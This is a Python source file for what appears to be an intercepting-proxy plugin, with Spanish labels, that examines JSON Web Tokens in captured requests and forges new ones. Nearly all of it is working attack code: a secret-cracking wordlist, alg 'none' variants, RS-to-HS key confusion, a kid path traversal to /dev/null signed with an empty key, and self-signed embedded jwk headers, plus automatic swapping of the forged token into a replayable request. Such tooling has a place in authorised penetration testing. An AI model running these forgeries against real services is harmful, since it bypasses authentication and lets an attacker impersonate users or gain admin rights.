import base64
import hashlib
import hmac
import json
import re
from datetime import datetime, timezone
from urllib.parse import urlsplit

FIELDS = [
    {"name": "attack", "label": "Cómo falsificar", "type": "select", "default": "none",
     "options": [
         {"value": "none", "label": "Sin firma (alg none)"},
         {"value": "secret", "label": "Firmar con una clave"},
         {"value": "confusion", "label": "Confusión RS → HS con la clave pública"},
         {"value": "kid", "label": "kid a un archivo vacío"},
         {"value": "jwk", "label": "Clave propia dentro del token (jwk)"}]},
    {"name": "claims", "label": "Cambios en el contenido (JSON)", "type": "textarea",
     "placeholder": '{"role": "admin", "exp": null}',
     "help": "Se mezclan con los del token; null quita uno."},
    {"name": "none_alg", "label": "Valor de alg", "type": "select", "default": "none",
     "options": ["none", "None", "NONE", "nOnE"], "show_if": {"attack": "none"}},
    {"name": "secret", "label": "Clave", "type": "password", "show_if": {"attack": "secret"}},
    {"name": "public_key", "label": "Clave pública (PEM)", "type": "textarea",
     "help": "Tal cual la publica el servidor: cada salto de línea cuenta.",
     "show_if": {"attack": "confusion"}},
    {"name": "kid", "label": "kid", "type": "text",
     "default": "../../../../../../../dev/null",
     "help": "Se firma con la clave vacía que daría ese archivo.",
     "show_if": {"attack": "kid"}},
    {"name": "words", "label": "Claves que probar", "type": "textarea",
     "help": "Una por línea, además de las habituales y las que salen del dominio."},
]
ACTIONS = [{"id": "examine", "label": "Examinar JWT"},
           {"id": "forge", "label": "Falsificar JWT → Repeater"}]

TOKEN = re.compile(r"eyJ[\w-]+\.[\w-]*\.[\w-]*")
HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
COMMON = """secret secret123 secretkey secret_key secret-key mysecret mysecretkey supersecret
super_secret changeme change_me password password1 passw0rd admin test testing key private
privatekey jwt jwtsecret jwt_secret jwt-secret jwtkey token tokensecret token_secret
accesstoken access_token_secret refresh_token_secret app appsecret app_secret api apikey
api_key api_secret default example development dev prod production staging local qwerty
123456 12345678 1234567890 0123456789 abc123 letmein root node express django laravel
your-256-bit-secret your-384-bit-secret your-512-bit-secret your_jwt_secret
your-secret-key your_secret_key shhhhh s3cr3t""".split()
SENSITIVE = re.compile(r"pass|pwd|secret|card|cvv|pin$|ssn|curp|rfc|phone|address|birth", re.I)


def decode(text):
    return base64.urlsafe_b64decode(text + "=" * (-len(text) % 4))


def encode(data):
    if not isinstance(data, bytes):
        data = json.dumps(data, separators=(",", ":"), ensure_ascii=False).encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def parse(token):
    """(cabecera, contenido) o None si no es un JWT."""
    try:
        head, payload = (json.loads(decode(part)) for part in token.split(".")[:2])
    except ValueError:
        return None
    return (head, payload) if isinstance(head, dict) and isinstance(payload, dict) else None


def find(request):
    """Tokens del request sin repetir; primero el de Authorization."""
    headers = sorted(request["headers"].items(), key=lambda h: h[0].lower() != "authorization")
    places = [str(value) for _, value in headers] + [request["url"], request["body"] or ""]
    found = dict.fromkeys(t for place in places for t in TOKEN.findall(place))
    return [t for t in found if parse(t)]


def sign(head, payload, key):
    message = f"{encode(head)}.{encode(payload)}"
    digest = hmac.new(key, message.encode(), HASHES[head["alg"]]).digest()
    return f"{message}.{encode(digest)}"


def candidates(cfg, url):
    yield ""
    yield from (w for w in (cfg.get("words") or "").splitlines() if w)
    yield from COMMON
    for label in (urlsplit(url).hostname or "").split("."):
        for end in ("", "123", "secret", "_secret", "-secret", "2024", "2025", "2026"):
            yield label + end


def crack(token, cfg, url):
    head, _ = parse(token)
    digest = HASHES.get(head.get("alg"))
    if not digest:
        return None
    message, signature = token.rsplit(".", 1)
    message, signature = message.encode(), decode(signature)
    for word in candidates(cfg, url):
        if hmac.compare_digest(hmac.new(word.encode(), message, digest).digest(), signature):
            return word
    return None


def when(value):
    try:
        return datetime.fromtimestamp(value, timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
    except (TypeError, ValueError, OverflowError, OSError):
        return "?"


def notes(token, cfg, url):
    head, payload = parse(token)
    alg = str(head.get("alg"))
    if alg.lower() == "none" or token.endswith("."):
        yield "No lleva firma: comprueba si el servidor lo acepta."
    elif alg in HASHES:
        word = crack(token, cfg, url)
        yield (f"CLAVE ENCONTRADA: {word!r}. Cualquiera puede firmar tokens." if word is not None
               else "La clave no está entre las probadas. Añade más, o usa hashcat -m 16500.")
    else:
        yield f"{alg} es asimétrico: prueba la confusión RS → HS si consigues la clave pública."
    for name in ("kid", "jku", "x5u", "jwk"):
        if name in head:
            yield f"La cabecera lleva {name}: el servidor podría confiar en él."
    now = datetime.now(timezone.utc).timestamp()
    exp, iat = payload.get("exp"), payload.get("iat")
    if not isinstance(exp, (int, float)):
        yield "No caduca (falta exp)."
    else:
        if exp < now:
            yield "Ya caducó: si el servidor lo acepta, no comprueba exp."
        if isinstance(iat, (int, float)) and exp - iat > 86400:
            yield f"Dura {round((exp - iat) / 86400, 1)} días."
    private = [k for k in payload if SENSITIVE.search(k)]
    if private:
        yield f"Datos sensibles a la vista: {', '.join(private)}."


def examine(request, cfg):
    tokens = find(request)
    if not tokens:
        return "Este request no lleva ningún JWT."
    out = []
    for i, token in enumerate(tokens[:5], 1):
        head, payload = parse(token)
        out += [f"── JWT {i} de {len(tokens)} ──", token, "",
                json.dumps(head, indent=2, ensure_ascii=False),
                json.dumps(payload, indent=2, ensure_ascii=False), ""]
        out += [f"{k}: {when(payload[k])}" for k in ("iat", "nbf", "exp") if k in payload]
        out += [f"• {note}" for note in notes(token, cfg, request["url"])] + [""]
    return "\n".join(out)


def with_own_key(head, payload):
    """Firma con una clave recién creada y mete la pública en la cabecera."""
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import padding, rsa
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    numbers = key.public_key().public_numbers()
    size = lambda n: n.to_bytes((n.bit_length() + 7) // 8, "big")  # noqa: E731
    kid = str(head.get("kid") or "falsario")
    head = {**head, "alg": "RS256", "kid": kid, "jwk": {
        "kty": "RSA", "use": "sig", "kid": kid, "n": encode(size(numbers.n)),
        "e": encode(size(numbers.e))}}
    message = f"{encode(head)}.{encode(payload)}"
    signature = key.sign(message.encode(), padding.PKCS1v15(), hashes.SHA256())
    return f"{message}.{encode(signature)}"


def forge(token, cfg):
    head, payload = parse(token)
    changes = json.loads(cfg.get("claims") or "{}")
    if not isinstance(changes, dict):
        raise ValueError("los cambios deben ser un objeto JSON")
    payload = {k: v for k, v in {**payload, **changes}.items()
               if not (k in changes and v is None)}
    attack = cfg["attack"]
    if attack == "none":
        return f"{encode({**head, 'alg': cfg['none_alg']})}.{encode(payload)}."
    if attack == "jwk":
        return with_own_key(head, payload)
    head["alg"] = head.get("alg") if head.get("alg") in HASHES else "HS256"
    if attack == "kid":
        return sign({**head, "kid": cfg["kid"]}, payload, b"")
    key = cfg.get("secret" if attack == "secret" else "public_key") or ""
    if not key:
        raise ValueError("falta la clave: ponla en las opciones de Falsario")
    return sign(head, payload, key.encode())


def on_action(action, request, cfg):
    if action == "examine":
        return examine(request, cfg)
    tokens = find(request)
    if not tokens:
        return "Este request no lleva ningún JWT."
    try:
        new = forge(tokens[0], cfg)
    except ValueError as e:
        return f"No se pudo falsificar: {e}"
    swap = lambda text: text.replace(tokens[0], new)  # noqa: E731
    headers = {k: [swap(x) for x in v] if isinstance(v, list) else swap(v)
               for k, v in request["headers"].items() if k.lower() != "content-length"}
    return {"request": {"method": request["method"], "url": swap(request["url"]),
                        "headers": headers, "body": swap(request["body"] or "")}}
